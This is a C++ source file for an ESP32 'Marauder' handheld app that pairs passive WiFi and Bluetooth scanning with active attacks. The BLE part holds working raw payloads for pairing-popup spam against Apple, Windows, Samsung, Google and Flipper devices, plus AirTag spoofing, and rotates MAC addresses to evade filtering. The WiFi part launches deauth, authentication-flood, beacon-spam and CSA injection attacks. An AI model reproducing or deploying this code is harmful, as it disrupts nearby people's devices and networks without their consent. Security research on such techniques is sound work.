#include "marauder_app.h"

#include <Arduino.h>
#include <Esp.h>
#include "NimBLEDevice.h"
#include <lvgl.h>
#include <string.h>

#include "../../ui/ui.h"
#include "../../ui/screens.h"
#include "../ui/marauder_ui.h"
#include "marauder_wifi_scan.h"
#include "../../ble_host.h"

extern "C" bool marauder_time_sync_busy();

extern WiFiScan wifi_scan_obj;
extern LinkedList<AccessPoint>* access_points;
extern LinkedList<Station>*     stations;
extern LinkedList<ProbeReqSsid>* probe_req_ssids;

extern "C" {
    extern uint8_t esp_base_mac_addr[6];
    esp_err_t esp_base_mac_addr_set(const uint8_t *mac);
}

namespace {

constexpr size_t kMaxVisibleBleDevices = 20;

enum class AppView {
    main_menu,
    bluetooth_menu,
    bluetooth_attacks,
    bluetooth_results,
    wifi_menu,
    wifi_attacks,
    wifi_results,
};

enum class BleScanState {
    idle,
    running,
};

enum class BleScanMode {
    // Passive scans (own NimBLE scan path)
    all,
    airtag,
    flipper,
    meta,
    skimmer,
    // Active attacks (wifi_scan_obj path)
    sour_apple,
    apple_juice,
    swiftpair,
    samsung,
    google,
    flipper_spam,
    spam_all,
    airtag_spoof,
};

enum class WiFiScanState {
    idle,
    running,
};

enum class WiFiMode {
    // Passive sniffing
    ap_scan,
    station,
    probe_sniff,
    deauth_sniff,
    chan_analyzer,
    // Active attacks
    beacon_spam,
    deauth_attack,
    auth_flood,
    csa_attack,
};

struct BleScanEntry {
    String mac;
    String name;
    int rssi = 0;
};

struct MarauderAppState {
    MarauderUiRefs ui = {};
    bool initialized = false;
    bool active = false;
    bool ble_initialized = false;
    bool wifi_setup_done = false;
    AppView view = AppView::main_menu;
    BleScanMode ble_mode = BleScanMode::all;
    WiFiMode wifi_mode = WiFiMode::ap_scan;
    WiFiScanState wifi_scan_state = WiFiScanState::idle;
    uint32_t wifi_last_chan_hop_ms = 0;
    uint32_t wifi_last_render_ms = 0;
    uint32_t ble_last_render_ms = 0;
    // Minimum ms between full list rebuilds — keeps scroll position stable.
    // 1500 ms is fast enough to feel live, slow enough not to kill scrolling.
    static constexpr uint32_t kWifiRenderIntervalMs = 1500;
    static constexpr uint32_t kBleRenderIntervalMs = 500;
    BleScanState ble_scan_state = BleScanState::idle;
    BleScanEntry ble_entries[kMaxVisibleBleDevices];
    size_t ble_entry_count = 0;
    lv_obj_t *prev_screen = nullptr;
    // Auto-timeout: auto-stop scans/attacks after this duration (5 min)
    static constexpr uint32_t kAutoTimeoutMs = 5 * 60 * 1000;
    uint32_t scan_start_ms = 0;
    // Non-blocking BLE spam state machine
    bool ble_spam_nimble_up = false;
    NimBLEServer *ble_spam_server = nullptr;
    uint8_t ble_spam_phase = 0;  // 0=build+start, 1=dwell, 2=stop+next
    uint32_t ble_spam_phase_ms = 0;
};

MarauderAppState app;

class MarauderBtScanAllCallbacks : public NimBLEScanCallbacks {
public:
    void onResult(const NimBLEAdvertisedDevice *advertised_device) override;
};

MarauderBtScanAllCallbacks bt_callbacks;

bool is_ble_attack(BleScanMode mode) {
    switch (mode) {
        case BleScanMode::sour_apple:
        case BleScanMode::apple_juice:
        case BleScanMode::swiftpair:
        case BleScanMode::samsung:
        case BleScanMode::google:
        case BleScanMode::flipper_spam:
        case BleScanMode::spam_all:
        case BleScanMode::airtag_spoof:
            return true;
        default:
            return false;
    }
}

uint8_t wifi_mode_to_constant(WiFiMode mode) {
    switch (mode) {
        // WIFI_SCAN_AP_STA uses apSnifferCallbackFull which populates access_points
        // and stations. WIFI_SCAN_AP only pcap-logs beacons without filling lists.
        case WiFiMode::ap_scan:       return WIFI_SCAN_AP_STA;
        case WiFiMode::station:       return WIFI_SCAN_AP_STA;
        case WiFiMode::probe_sniff:   return WIFI_SCAN_PROBE;
        case WiFiMode::deauth_sniff:  return WIFI_SCAN_DEAUTH;
        case WiFiMode::chan_analyzer:  return WIFI_SCAN_CHAN_ACT;
        case WiFiMode::beacon_spam:   return WIFI_ATTACK_BEACON_SPAM;
        case WiFiMode::deauth_attack: return WIFI_ATTACK_DEAUTH_MANUAL;
        case WiFiMode::auth_flood:    return WIFI_ATTACK_AUTH;
        case WiFiMode::csa_attack:    return WIFI_ATTACK_CSA;
    }
    return WIFI_SCAN_OFF;
}

bool is_wifi_attack(WiFiMode mode) {
    switch (mode) {
        case WiFiMode::beacon_spam:
        case WiFiMode::deauth_attack:
        case WiFiMode::auth_flood:
        case WiFiMode::csa_attack:
            return true;
        default:
            return false;
    }
}

const char *wifi_mode_title(WiFiMode mode) {
    switch (mode) {
        case WiFiMode::ap_scan:       return "AP Scan";
        case WiFiMode::station:       return "Station Scan";
        case WiFiMode::probe_sniff:   return "Probe Sniff";
        case WiFiMode::deauth_sniff:  return "Deauth Sniff";
        case WiFiMode::chan_analyzer:  return "Chan Scan";
        case WiFiMode::beacon_spam:   return "Beacon Spam";
        case WiFiMode::deauth_attack: return "Deauth Attack";
        case WiFiMode::auth_flood:    return "Auth Flood";
        case WiFiMode::csa_attack:    return "CSA Attack";
    }
    return "WiFi";
}

const char *wifi_mode_hint(WiFiMode mode) {
    switch (mode) {
        case WiFiMode::ap_scan:       return "Sniffing nearby access points";
        case WiFiMode::station:       return "Sniffing connected stations";
        case WiFiMode::probe_sniff:   return "Capturing probe requests";
        case WiFiMode::deauth_sniff:  return "Sniffing deauth frames";
        case WiFiMode::chan_analyzer:  return "Channel activity analyzer";
        case WiFiMode::beacon_spam:   return "Spamming random beacon SSIDs";
        case WiFiMode::deauth_attack: return "WARNING: deauth broadcast";
        case WiFiMode::auth_flood:    return "WARNING: auth frame flood";
        case WiFiMode::csa_attack:    return "WARNING: CSA frame injection";
    }
    return "WiFi";
}


const char *ble_mode_title(BleScanMode mode) {
    switch (mode) {
        case BleScanMode::all:          return "BT All";
        case BleScanMode::airtag:       return "AirTag";
        case BleScanMode::flipper:      return "Flipper";
        case BleScanMode::meta:         return "Meta";
        case BleScanMode::skimmer:      return "Skimmer";
        case BleScanMode::sour_apple:   return "Sour Apple";
        case BleScanMode::apple_juice:  return "Apple Juice";
        case BleScanMode::swiftpair:    return "SwiftPair";
        case BleScanMode::samsung:      return "Samsung Spam";
        case BleScanMode::google:       return "Google Spam";
        case BleScanMode::flipper_spam: return "Flipper Spam";
        case BleScanMode::spam_all:     return "Spam All";
        case BleScanMode::airtag_spoof: return "AirTag Spoof";
    }
    return "Bluetooth";
}

const char *ble_mode_hint(BleScanMode mode) {
    switch (mode) {
        case BleScanMode::all:          return "Nearby BLE advertisements";
        case BleScanMode::airtag:       return "Apple Find My style beacons";
        case BleScanMode::flipper:      return "Flipper advertising pattern";
        case BleScanMode::meta:         return "Meta and Ray-Ban devices";
        case BleScanMode::skimmer:      return "HC-03/05/06 skimmer devices";
        case BleScanMode::sour_apple:   return "Spamming Apple pairing popups";
        case BleScanMode::apple_juice:  return "Spamming Apple Juice popups";
        case BleScanMode::swiftpair:    return "Spamming Windows SwiftPair";
        case BleScanMode::samsung:      return "Spamming Samsung pairing";
        case BleScanMode::google:       return "Spamming Google device pairing";
        case BleScanMode::flipper_spam: return "Spamming Flipper Zero ads";
        case BleScanMode::spam_all:     return "Spamming all BLE device types";
        case BleScanMode::airtag_spoof: return "Spoofing AirTag advertisement";
    }
    return "Bluetooth";
}

void set_hidden(lv_obj_t *obj, bool hidden) {
    if (!obj) {
        return;
    }

    if (hidden) {
        lv_obj_add_flag(obj, LV_OBJ_FLAG_HIDDEN);
    } else {
        lv_obj_clear_flag(obj, LV_OBJ_FLAG_HIDDEN);
    }
}

void set_status(const char *text) {
    if (app.ui.status_label) {
        lv_label_set_text(app.ui.status_label, text);
    }
}

// Returns true if the results list (or any descendant) is currently being
// touched / scrolled by the active input device.  Used to guard lv_obj_clean
// calls that would delete the object under the indev pointer.
static bool results_list_is_active() {
    if (!app.ui.results_list) {
        return false;
    }
    if (lv_obj_has_state(app.ui.results_list, LV_STATE_PRESSED)) {
        return true;
    }
    if (lv_obj_has_state(app.ui.results_list, LV_STATE_SCROLLED)) {
        return true;
    }
    // lv_indev_get_active_obj() returns the object currently tracked by the
    // pointer indev (available in LVGL 9.x; replaces lv_indev_get_obj_act).
    // Walk the parent chain manually because lv_obj_has_ancestor is not in
    // this build of LVGL.
    lv_obj_t *active_obj = lv_indev_get_active_obj();
    if (active_obj) {
        lv_obj_t *obj = active_obj;
        while (obj) {
            if (obj == app.ui.results_list) {
                return true;
            }
            obj = lv_obj_get_parent(obj);
        }
    }
    return false;
}

void clear_results() {
    if (!app.ui.results_list) {
        return;
    }

    lv_obj_clean(app.ui.results_list);
}

void add_result_header(const char *text) {
    lv_obj_t *header = lv_label_create(app.ui.results_list);
    lv_label_set_text(header, text);
    lv_obj_set_style_text_color(header, lv_color_hex(0xf6a210), LV_PART_MAIN | LV_STATE_DEFAULT);
    lv_obj_set_style_bg_opa(header, LV_OPA_TRANSP, LV_PART_MAIN | LV_STATE_DEFAULT);
    lv_obj_set_width(header, LV_PCT(100));
    lv_obj_add_flag(header, LV_OBJ_FLAG_EVENT_BUBBLE);
}

void add_result_row(const char *text) {
    lv_obj_t *label = lv_label_create(app.ui.results_list);
    lv_label_set_text(label, text);
    lv_obj_set_style_text_color(label, lv_color_hex(0xc7d1db), LV_PART_MAIN | LV_STATE_DEFAULT);
    lv_obj_set_style_bg_opa(label, LV_OPA_TRANSP, LV_PART_MAIN | LV_STATE_DEFAULT);
    lv_obj_set_width(label, LV_PCT(100));
    lv_obj_add_flag(label, LV_OBJ_FLAG_EVENT_BUBBLE);
}

bool payload_has_airtag_signature(const std::vector<uint8_t> &payload) {
    if (payload.size() < 4) {
        return false;
    }

    for (size_t i = 0; i + 3 < payload.size(); ++i) {
        const uint8_t a = static_cast<uint8_t>(payload[i]);
        const uint8_t b = static_cast<uint8_t>(payload[i + 1]);
        const uint8_t c = static_cast<uint8_t>(payload[i + 2]);
        const uint8_t d = static_cast<uint8_t>(payload[i + 3]);
        if ((a == 0x1E && b == 0xFF && c == 0x4C && d == 0x00) ||
            (a == 0x4C && b == 0x00 && c == 0x12 && d == 0x19)) {
            return true;
        }
    }

    return false;
}

bool payload_has_flipper_signature(const std::vector<uint8_t> &payload) {
    if (payload.size() < 2) {
        return false;
    }

    for (size_t i = 0; i + 1 < payload.size(); ++i) {
        const uint8_t a = static_cast<uint8_t>(payload[i]);
        const uint8_t b = static_cast<uint8_t>(payload[i + 1]);
        if ((a == 0x81 || a == 0x82 || a == 0x83) && b == 0x30) {
            return true;
        }
    }

    return false;
}

bool looks_like_meta(const NimBLEAdvertisedDevice &advertised_device) {
    const std::string name = advertised_device.getName();
    if (name.find("Meta") != std::string::npos ||
        name.find("Ray-Ban") != std::string::npos ||
        name.find("RayBan") != std::string::npos ||
        name.find("ray-ban") != std::string::npos ||
        name.find("rayban") != std::string::npos) {
        return true;
    }

    if (!advertised_device.haveManufacturerData()) {
        return false;
    }

    const std::string manufacturer = advertised_device.getManufacturerData();
    if (manufacturer.size() < 2) {
        return false;
    }

    const uint16_t company_id =
        static_cast<uint8_t>(manufacturer[0]) | (static_cast<uint16_t>(static_cast<uint8_t>(manufacturer[1])) << 8);
    return company_id == 0xFD5F || company_id == 0xFEB7 || company_id == 0xFEB8 || company_id == 0x0D53;
}

bool looks_like_skimmer(const NimBLEAdvertisedDevice &advertised_device) {
    const std::string name = advertised_device.getName();
    return name == "HC-03" || name == "HC-05" || name == "HC-06";
}

bool ble_device_matches_mode(const NimBLEAdvertisedDevice &advertised_device) {
    if (app.ble_mode == BleScanMode::all) {
        return true;
    }

    const std::vector<uint8_t> payload = advertised_device.getPayload();

    if (app.ble_mode == BleScanMode::airtag) {
        return payload_has_airtag_signature(payload);
    }

    if (app.ble_mode == BleScanMode::flipper) {
        return payload_has_flipper_signature(payload);
    }

    if (app.ble_mode == BleScanMode::skimmer) {
        return looks_like_skimmer(advertised_device);
    }

    return looks_like_meta(advertised_device);
}

void hide_all_bt_buttons() {
    set_hidden(app.ui.wifi_scan_button, true);
    set_hidden(app.ui.bluetooth_button, true);
    set_hidden(app.ui.bt_all_button, true);
    set_hidden(app.ui.bt_airtag_button, true);
    set_hidden(app.ui.bt_flipper_button, true);
    set_hidden(app.ui.bt_meta_button, true);
    set_hidden(app.ui.bt_skimmer_button, true);
    set_hidden(app.ui.bt_attacks_button, true);
    set_hidden(app.ui.bt_sour_apple_button, true);
    set_hidden(app.ui.bt_apple_juice_button, true);
    set_hidden(app.ui.bt_swiftpair_button, true);
    set_hidden(app.ui.bt_samsung_button, true);
    set_hidden(app.ui.bt_google_button, true);
    set_hidden(app.ui.bt_flipper_spam_button, true);
    set_hidden(app.ui.bt_spam_all_button, true);
    set_hidden(app.ui.bt_airtag_spoof_button, true);
}

void hide_all_wifi_buttons() {
    set_hidden(app.ui.wifi_ap_scan_button,       true);
    set_hidden(app.ui.wifi_station_button,       true);
    set_hidden(app.ui.wifi_probe_button,         true);
    set_hidden(app.ui.wifi_deauth_sniff_button,  true);
    set_hidden(app.ui.wifi_chan_analyzer_button,  true);
    set_hidden(app.ui.wifi_scans_attacks_button, true);
    set_hidden(app.ui.wifi_beacon_spam_button,   true);
    set_hidden(app.ui.wifi_deauth_attack_button, true);
    set_hidden(app.ui.wifi_auth_flood_button,    true);
    set_hidden(app.ui.wifi_csa_button,           true);
}

void hide_all_action_buttons() {
    hide_all_bt_buttons();
    hide_all_wifi_buttons();
}

void show_main_menu() {
    app.view = AppView::main_menu;
    lv_label_set_text(app.ui.title_label, "Marauder");
    hide_all_action_buttons();
    set_hidden(app.ui.wifi_scan_button, false);
    set_hidden(app.ui.bluetooth_button, false);
    set_hidden(app.ui.results_list, false);
    lv_obj_set_pos(app.ui.results_list, 24, 198);
    lv_obj_set_size(app.ui.results_list, 362, 190);
    lv_label_set_text(app.ui.back_label, "Back");
    clear_results();
    add_result_header("Tools");
    add_result_row("WiFi: AP/Station/Probe/Deauth/Chan + attacks");
    add_result_row("Bluetooth: BLE scan and spam attacks");
    set_status("Ready");
}

void show_bluetooth_menu() {
    app.view = AppView::bluetooth_menu;
    set_hidden(app.ui.ble_stop_button, true);
    lv_label_set_text(app.ui.title_label, "Bluetooth");
    hide_all_action_buttons();
    set_hidden(app.ui.bt_all_button, false);
    set_hidden(app.ui.bt_airtag_button, false);
    set_hidden(app.ui.bt_flipper_button, false);
    set_hidden(app.ui.bt_meta_button, false);
    set_hidden(app.ui.bt_skimmer_button, false);
    set_hidden(app.ui.bt_attacks_button, false);
    // Hide the results list — 3 rows of buttons fill the usable area
    set_hidden(app.ui.results_list, true);
    lv_label_set_text(app.ui.back_label, "Close");
    set_status("Scan: All / AirTag / Flipper / Meta / Skimmer    Attacks >>");
}

void show_bluetooth_attacks() {
    app.view = AppView::bluetooth_attacks;
    lv_label_set_text(app.ui.title_label, "BT Attacks");
    hide_all_action_buttons();
    set_hidden(app.ui.bt_sour_apple_button, false);
    set_hidden(app.ui.bt_apple_juice_button, false);
    set_hidden(app.ui.bt_swiftpair_button, false);
    set_hidden(app.ui.bt_samsung_button, false);
    set_hidden(app.ui.bt_google_button, false);
    set_hidden(app.ui.bt_flipper_spam_button, false);
    set_hidden(app.ui.bt_spam_all_button, false);
    set_hidden(app.ui.bt_airtag_spoof_button, false);
    // Hide the results list — 4 rows of buttons fill the usable area
    set_hidden(app.ui.results_list, true);
    lv_label_set_text(app.ui.back_label, "Back");
    set_status("WARNING: BLE spam attacks. Tap to start.");
}

void show_bluetooth_results() {
    app.view = AppView::bluetooth_results;
    lv_label_set_text(app.ui.title_label, ble_mode_title(app.ble_mode));
    hide_all_action_buttons();
    set_hidden(app.ui.results_list, false);
    // No action buttons visible — expand list to use the freed space.
    lv_obj_set_pos(app.ui.results_list, 24, 145);
    lv_obj_set_size(app.ui.results_list, 362, 245);
    lv_label_set_text(app.ui.back_label, "Back");
    set_hidden(app.ui.ble_stop_button, false);
}

void show_wifi_menu() {
    app.view = AppView::wifi_menu;
    lv_label_set_text(app.ui.title_label, "WiFi");
    hide_all_action_buttons();
    set_hidden(app.ui.wifi_ap_scan_button,       false);
    set_hidden(app.ui.wifi_station_button,       false);
    set_hidden(app.ui.wifi_probe_button,         false);
    set_hidden(app.ui.wifi_deauth_sniff_button,  false);
    set_hidden(app.ui.wifi_chan_analyzer_button,  false);
    set_hidden(app.ui.wifi_scans_attacks_button, false);
    set_hidden(app.ui.results_list, true);
    lv_label_set_text(app.ui.back_label, "Close");
    set_status("AP / Station / Probe / Deauth / Chan    Attacks >>");
}

void show_wifi_attacks() {
    app.view = AppView::wifi_attacks;
    lv_label_set_text(app.ui.title_label, "WiFi Attacks");
    hide_all_action_buttons();
    set_hidden(app.ui.wifi_beacon_spam_button,   false);
    set_hidden(app.ui.wifi_deauth_attack_button, false);
    set_hidden(app.ui.wifi_auth_flood_button,    false);
    set_hidden(app.ui.wifi_csa_button,           false);
    set_hidden(app.ui.results_list, true);
    lv_label_set_text(app.ui.back_label, "Back");
    set_status("WARNING: active WiFi attack modes. Tap to start.");
}

void show_wifi_results() {
    app.view = AppView::wifi_results;
    lv_label_set_text(app.ui.title_label, wifi_mode_title(app.wifi_mode));
    hide_all_action_buttons();
    set_hidden(app.ui.results_list, false);
    lv_obj_set_pos(app.ui.results_list, 24, 145);
    lv_obj_set_size(app.ui.results_list, 362, 245);
    lv_label_set_text(app.ui.back_label, "Back");
    set_hidden(app.ui.ble_stop_button, true);
    set_hidden(app.ui.wifi_stop_button, false);
}

void reset_ble_entries() {
    app.ble_entry_count = 0;
}

void upsert_ble_entry(const NimBLEAdvertisedDevice &advertised_device) {
    if (!ble_device_matches_mode(advertised_device)) {
        return;
    }

    String mac = advertised_device.getAddress().toString().c_str();
    String name = advertised_device.getName().length() ? advertised_device.getName().c_str() : String("<unnamed>");
    int rssi = advertised_device.getRSSI();

    for (size_t i = 0; i < app.ble_entry_count; ++i) {
        if (app.ble_entries[i].mac != mac) {
            continue;
        }

        app.ble_entries[i].name = name;
        app.ble_entries[i].rssi = rssi;
        return;
    }

    if (app.ble_entry_count >= kMaxVisibleBleDevices) {
        return;
    }

    BleScanEntry &entry = app.ble_entries[app.ble_entry_count++];
    entry.mac = mac;
    entry.name = name;
    entry.rssi = rssi;
}

void stop_ble_scan() {
    if (!app.ble_initialized) {
        app.ble_scan_state = BleScanState::idle;
        set_hidden(app.ui.ble_stop_button, true);
        return;
    }

    NimBLEScan *scan = NimBLEDevice::getScan();
    if (scan && scan->isScanning()) {
        scan->stop();
    }
    if (scan) {
        scan->clearResults();
    }
    NimBLEDevice::deinit();
    app.ble_initialized = false;
    app.ble_scan_state = BleScanState::idle;
    set_hidden(app.ui.ble_stop_button, true);
    if (app.active) {
        show_bluetooth_menu();
    }
    ble_host_restart();
}

// ---------------------------------------------------------------------------
// Standalone BLE attack helpers (ported from Marauder WiFiScan / Spooks4576)
// ---------------------------------------------------------------------------

static void ble_set_random_mac() {
    uint8_t mac[6];
    mac[0] = 0x02;
    for (int i = 1; i < 6; ++i) {
        mac[i] = (uint8_t)random(0, 256);
    }
    esp_base_mac_addr_set(mac);
}

static NimBLEAdvertisementData ble_build_payload(BleScanMode mode) {
    NimBLEAdvertisementData adv;
    uint8_t *raw = nullptr;
    size_t raw_len = 0;
    uint8_t i = 0;

    switch (mode) {
        // ---- Apple Sour Apple ----
        case BleScanMode::sour_apple:
        case BleScanMode::apple_juice: {
            if (random(10) > 0) {
                raw_len = 11;
                raw = new uint8_t[raw_len];
                raw[i++] = 0x0A;
                raw[i++] = 0xFF;
                raw[i++] = 0x4C;
                raw[i++] = 0x00;
                raw[i++] = 0x0F;
                raw[i++] = 0x05;
                raw[i++] = 0xC0;
                const uint8_t types[] = {0x27, 0x09, 0x02, 0x1e, 0x2b, 0x2f, 0x01, 0x06, 0x20};
                raw[i++] = types[rand() % sizeof(types)];
                raw[i++] = (uint8_t)random(256);
                raw[i++] = (uint8_t)random(256);
                raw[i++] = (uint8_t)random(256);
            } else {
                raw_len = 21;
                raw = new uint8_t[raw_len];
                raw[i++] = 0x14;
                raw[i++] = 0xFF;
                raw[i++] = 0x4C;
                raw[i++] = 0x00;
                raw[i++] = 0x07;
                raw[i++] = 0x0F;
                raw[i++] = 0x00;
                const uint16_t device_types[] = {0x0220,0x0F20,0x1320,0x1420,0x0E20,0x0A20,0x0055,0x0C20,0x1120,0x0520,0x1020,0x0920,0x1720,0x1220,0x1620};
                uint16_t t = device_types[rand() % (sizeof(device_types)/sizeof(device_types[0]))];
                raw[i++] = (uint8_t)((t >> 8) & 0xFF);
                raw[i++] = (uint8_t)((t >> 0) & 0xFF);
                raw[i++] = 0xAC; raw[i++] = 0x90; raw[i++] = 0x85;
                raw[i++] = 0x75; raw[i++] = 0x94; raw[i++] = 0x65;
                raw[i++] = (uint8_t)random(256); raw[i++] = (uint8_t)random(256);
                raw[i++] = (uint8_t)random(256); raw[i++] = (uint8_t)random(256);
                raw[i++] = (uint8_t)random(256); raw[i++] = 0x00;
            }
            adv.addData(raw, raw_len);
            break;
        }
        // ---- SwiftPair ----
        case BleScanMode::swiftpair: {
            const char *name_chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
            int name_len = random(1, 11);
            char *name = (char *)malloc(name_len + 1);
            for (int k = 0; k < name_len; ++k) name[k] = name_chars[rand() % 52];
            name[name_len] = '\0';
            raw_len = 7 + name_len;
            raw = new uint8_t[raw_len];
            raw[i++] = (uint8_t)(6 + name_len);
            raw[i++] = 0xFF;
            raw[i++] = 0x06; raw[i++] = 0x00;
            raw[i++] = 0x03; raw[i++] = 0x00; raw[i++] = 0x80;
            memcpy(&raw[i], name, name_len);
            free(name);
            adv.addData(raw, raw_len);
            break;
        }
        // ---- Samsung ----
        case BleScanMode::samsung: {
            static const uint8_t watch_models[] = {0x1A,0x02,0x03,0x06,0x07,0x08,0x09,0x0B,0x0C,0x11,0x12,0x14,0x16,0x17,0x1C,0x1D,0x20};
            raw_len = 15;
            raw = new uint8_t[raw_len];
            raw[i++] = 14;
            raw[i++] = 0xFF;
            raw[i++] = 0x75; raw[i++] = 0x00;
            raw[i++] = 0x01; raw[i++] = 0x00; raw[i++] = 0x02;
            raw[i++] = 0x00; raw[i++] = 0x01; raw[i++] = 0x01;
            raw[i++] = 0xFF; raw[i++] = 0x00; raw[i++] = 0x00;
            raw[i++] = 0x43;
            raw[i++] = watch_models[rand() % (sizeof(watch_models))];
            adv.addData(raw, raw_len);
            break;
        }
        // ---- Google Fast Pair ----
        case BleScanMode::google: {
            raw_len = 14;
            raw = new uint8_t[raw_len];
            raw[i++] = 3;   raw[i++] = 0x03; raw[i++] = 0x2C; raw[i++] = 0xFE;
            raw[i++] = 6;   raw[i++] = 0x16; raw[i++] = 0x2C; raw[i++] = 0xFE;
            raw[i++] = 0x00; raw[i++] = 0xB7; raw[i++] = 0x27;
            raw[i++] = 2;   raw[i++] = 0x0A;
            raw[i++] = (uint8_t)((rand() % 120) - 100);
            adv.addData(raw, raw_len);
            break;
        }
        // ---- Flipper Zero spam ----
        case BleScanMode::flipper_spam: {
            char name[6]; name[0] = 'A' + rand() % 26;
            for (int k = 1; k < 5; ++k) name[k] = 'a' + rand() % 26;
            name[5] = '\0';
            raw_len = 31;
            raw = new uint8_t[raw_len]();
            raw[i++] = 0x02; raw[i++] = 0x01; raw[i++] = 0x06;
            raw[i++] = 0x06; raw[i++] = 0x09;
            memcpy(&raw[i], name, 5); i += 5;
            raw[i++] = 0x03; raw[i++] = 0x02;
            raw[i++] = 0x80 + (rand() % 3) + 1;
            raw[i++] = 0x30;
            raw[i++] = 0x02; raw[i++] = 0x0A; raw[i++] = 0x00;
            raw[i++] = 0x05; raw[i++] = 0xFF;
            raw[i++] = 0xBA; raw[i++] = 0x0F;
            raw[i++] = 0x4C; raw[i++] = 0x75; raw[i++] = 0x67;
            raw[i++] = 0x26; raw[i++] = 0xE1; raw[i++] = 0x80;
            adv.addData(raw, i);
            break;
        }
        // ---- AirTag spoof ----
        case BleScanMode::airtag_spoof: {
            // Generic FindMy-compatible beacon (0x4C 0x00 0x12 0x19 ...)
            raw_len = 31;
            raw = new uint8_t[raw_len]();
            raw[i++] = 0x1E; raw[i++] = 0xFF;
            raw[i++] = 0x4C; raw[i++] = 0x00;
            raw[i++] = 0x12; raw[i++] = 0x19;
            raw[i++] = 0x10;
            // 22 bytes of random public key material
            for (int k = 0; k < 22; ++k) raw[i++] = (uint8_t)random(256);
            raw[i++] = 0x00;
            adv.addData(raw, i);
            break;
        }
        default:
            break;
    }

    delete[] raw;
    return adv;
}

// Non-blocking BLE spam: keeps NimBLE initialized, only cycles advertisements.
// Returns immediately each call; uses app.ble_spam_phase to track progress.
static uint8_t spam_all_idx = 0;

static void ble_spam_tick_nonblocking(BleScanMode mode) {
    uint32_t now = millis();

    // Phase 0: build payload and start advertising
    if (app.ble_spam_phase == 0) {
        // Check free heap
        if (ESP.getFreeHeap() < 40000) {
            app.ble_spam_phase_ms = now;
            app.ble_spam_phase = 1;  // wait a bit
            return;
        }

        // Determine which payload to send
        BleScanMode payload_mode = mode;
        if (mode == BleScanMode::spam_all) {
            const BleScanMode spam_all_cycle[] = {
                BleScanMode::sour_apple,
                BleScanMode::swiftpair,
                BleScanMode::samsung,
                BleScanMode::google,
                BleScanMode::flipper_spam,
            };
            payload_mode = spam_all_cycle[spam_all_idx % 5];
            ++spam_all_idx;
        }

        // Initialize NimBLE once and keep it up
        if (!app.ble_spam_nimble_up) {
            ble_set_random_mac();
            NimBLEDevice::init("");
            app.ble_spam_nimble_up = true;
        } else {
            // Rotate MAC periodically (every 10 packets) to avoid filtering
            if ((spam_all_idx % 10) == 0) {
                ble_set_random_mac();
            }
        }

        if (!app.ble_spam_server) {
            app.ble_spam_server = NimBLEDevice::createServer();
        }
        if (!app.ble_spam_server) {
            app.ble_spam_phase_ms = now;
            app.ble_spam_phase = 1;
            return;
        }
        NimBLEAdvertising *adv = app.ble_spam_server->getAdvertising();
        if (!adv) {
            app.ble_spam_phase_ms = now;
            app.ble_spam_phase = 1;
            return;
        }

        NimBLEAdvertisementData adv_data = ble_build_payload(payload_mode);
        adv->setAdvertisementData(adv_data);
        adv->setConnectableMode(BLE_GAP_CONN_MODE_NON);
        adv->setMinInterval(0x20);
        adv->setMaxInterval(0x20);
        adv->start();

        app.ble_spam_phase = 1;
        app.ble_spam_phase_ms = now;
        return;
    }

    // Phase 1: dwell — wait 50ms for the advertisement to be broadcast
    if (app.ble_spam_phase == 1) {
        if (now - app.ble_spam_phase_ms < 50) {
            return;  // yield to LVGL
        }
        // Stop advertising
        if (app.ble_spam_server) {
            NimBLEAdvertising *adv = app.ble_spam_server->getAdvertising();
            if (adv) adv->stop();
        }
        app.ble_spam_phase = 2;
        app.ble_spam_phase_ms = now;
        return;
    }

    // Phase 2: brief settle, then cycle back to phase 0
    if (app.ble_spam_phase == 2) {
        if (now - app.ble_spam_phase_ms < 5) {
            return;  // yield to LVGL
        }
        app.ble_spam_phase = 0;
        return;
    }
}

static void ble_spam_teardown() {
    if (app.ble_spam_nimble_up) {
        if (app.ble_spam_server) {
            NimBLEAdvertising *adv = app.ble_spam_server->getAdvertising();
            if (adv) adv->stop();
        }
        app.ble_spam_server = nullptr;
        NimBLEDevice::deinit();
        app.ble_spam_nimble_up = false;
    }
    app.ble_spam_phase = 0;
}

static uint32_t attack_packet_count = 0;

void inject_csa_target_ap() {
    if (!access_points) {
        return;
    }

    AccessPoint ap = {};
    ap.essid = "broadcast";
    ap.channel = wifi_scan_obj.set_channel;
    memcpy(ap.bssid, esp_base_mac_addr, 6);
    ap.selected = true;
    ap.stations = new LinkedList<uint16_t>();
    access_points->add(ap);
}

void force_stop_all_rf() {
    if (app.wifi_scan_state == WiFiScanState::running) {
        wifi_scan_obj.StopScan(wifi_mode_to_constant(app.wifi_mode));
        app.wifi_scan_state = WiFiScanState::idle;
        set_hidden(app.ui.wifi_stop_button, true);
    }

    if (app.ble_scan_state == BleScanState::running) {
        if (is_ble_attack(app.ble_mode)) {
            ble_spam_teardown();
        } else if (app.ble_initialized) {
            NimBLEScan *scan = NimBLEDevice::getScan();
            if (scan && scan->isScanning()) {
                scan->stop();
            }
            if (scan) {
                scan->clearResults();
            }
            NimBLEDevice::deinit();
            app.ble_initialized = false;
        }
        app.ble_scan_state = BleScanState::idle;
        set_hidden(app.ui.ble_stop_button, true);
        ble_host_restart();
    }
}

void start_ble_attack(BleScanMode mode) {
    if (app.wifi_scan_state == WiFiScanState::running) {
        set_status("WiFi scan already running");
        return;
    }

    if (app.ble_scan_state == BleScanState::running) {
        set_status("BLE already active \xe2\x80\x94 stop first");
        return;
    }

    ble_host_shutdown();

    app.ble_mode = mode;
    app.ble_spam_phase = 0;
    app.ble_spam_nimble_up = false;
    app.ble_spam_server = nullptr;
    attack_packet_count = 0;
    app.scan_start_ms = millis();
    app.ble_last_render_ms = 0;
    show_bluetooth_results();
    clear_results();
    add_result_header(ble_mode_title(mode));
    add_result_row(ble_mode_hint(mode));
    add_result_row("Transmitting...");
    app.ble_scan_state = BleScanState::running;
    set_status(ble_mode_title(mode));
}

void stop_ble_attack() {
    app.ble_scan_state = BleScanState::idle;
    ble_spam_teardown();
    set_hidden(app.ui.ble_stop_button, true);
    if (app.active) {
        show_bluetooth_attacks();
    }
    ble_host_restart();
}

void finish_ble_attack() {
    if (app.ble_scan_state != BleScanState::running) {
        return;
    }

    ble_spam_tick_nonblocking(app.ble_mode);
    // Count a packet each time we complete a full cycle (phase wraps to 0)
    if (app.ble_spam_phase == 0) {
        ++attack_packet_count;
    }

    char line[80] = {};
    snprintf(line, sizeof(line), "%s  %lu pkts", ble_mode_title(app.ble_mode), (unsigned long)attack_packet_count);
    set_status(line);
}

// ---------------------------------------------------------------------------
